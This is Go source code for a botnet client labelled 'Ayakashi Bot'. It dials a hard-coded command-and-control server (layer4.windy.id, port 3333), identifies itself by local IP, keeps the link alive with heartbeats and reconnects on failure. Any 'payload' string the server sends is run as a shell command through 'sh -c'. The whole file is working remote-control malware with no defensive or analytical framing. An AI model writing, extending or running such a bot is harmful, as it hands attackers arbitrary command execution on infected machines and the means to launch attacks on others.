package main

import (
	"bufio"
	"encoding/json"
	"fmt"
	"log"
	"net"
	"os"
	"os/exec"
	"os/signal"
	"syscall"
	"time"
)

// ============================================================
//  CONFIG
// ============================================================

const (
	CNCHost = "layer4.windy.id" // CNC server hostname
	CNCPort = "3333"            // CNC TCP port
)

var CNCAddr = CNCHost + ":" + CNCPort

// ============================================================
//  COMMAND TYPE
// ============================================================

type Command struct {
	Type    string `json:"type"`
	Payload string `json:"payload"`
}

// getLocalIP returns the local IP address
func getLocalIP() string {
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return "0.0.0.0"
	}
	for _, addr := range addrs {
		if ipnet, ok := addr.(*net.IPNet); ok && !ipnet.IP.IsLoopback() {
			if ipnet.IP.To4() != nil {
				return ipnet.IP.String()
			}
		}
	}
	return "0.0.0.0"
}

// ============================================================
//  EXECUTE PAYLOAD
// ============================================================

func executePayload(payload string) {
	if payload == "" {
		return
	}

	log.Printf("[EXEC] Executing payload: %s", payload)

	go func(command string) {
		proc := exec.Command("sh", "-c", command)
		proc.Stdout = os.Stdout
		proc.Stderr = os.Stderr
		err := proc.Run()
		if err != nil {
			log.Printf("[EXEC] Payload finished with error: %v", err)
		} else {
			log.Printf("[EXEC] Payload completed successfully")
		}
	}(payload)
}

// ============================================================
//  TCP CLIENT
// ============================================================

func connectToCNC(stopCh <-chan struct{}) {
	for {
		select {
		case <-stopCh:
			return
		default:
		}

		log.Printf("[TCP] Connecting to CNC: %s ...", CNCAddr)
		conn, err := net.Dial("tcp", CNCAddr)
		if err != nil {
			log.Printf("[TCP] Connection failed: %v", err)
			time.Sleep(2 * time.Second)
			continue
		}

		log.Printf("[TCP] Connected to CNC: %s", CNCAddr)

		// Handshake
		id := map[string]interface{}{
			"name":   "Node-" + getLocalIP(),
			"apikey": "network",
		}
		json.NewEncoder(conn).Encode(id)

		// Heartbeat
		heartDone := make(chan struct{})
		go func() {
			defer close(heartDone)
			ticker := time.NewTicker(30 * time.Second)
			defer ticker.Stop()
			for {
				select {
				case <-ticker.C:
					_, err := conn.Write([]byte("ping\n"))
					if err != nil {
						return
					}
				case <-stopCh:
					conn.Close()
					return
				}
			}
		}()

		// Read commands
		scanner := bufio.NewScanner(conn)
		for scanner.Scan() {
			line := scanner.Text()
			if line == "pong" || line == "" {
				continue
			}

			var cmd Command
			if err := json.Unmarshal([]byte(line), &cmd); err != nil {
				continue
			}

			if cmd.Type == "payload" {
				executePayload(cmd.Payload)
			}
		}

		conn.Close()
		log.Printf("[TCP] Disconnected. Reconnecting...")
		time.Sleep(2 * time.Second)
	}
}

// ============================================================
//  MAIN
// ============================================================

func main() {
	fmt.Println("Ayakashi Bot (Payload Only)")
	fmt.Printf("CNC Server : %s\n", CNCAddr)

	stopCh := make(chan struct{})
	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, os.Interrupt, syscall.SIGTERM, syscall.SIGINT)
	go func() {
		<-sigCh
		close(stopCh)
	}()

	connectToCNC(stopCh)
}
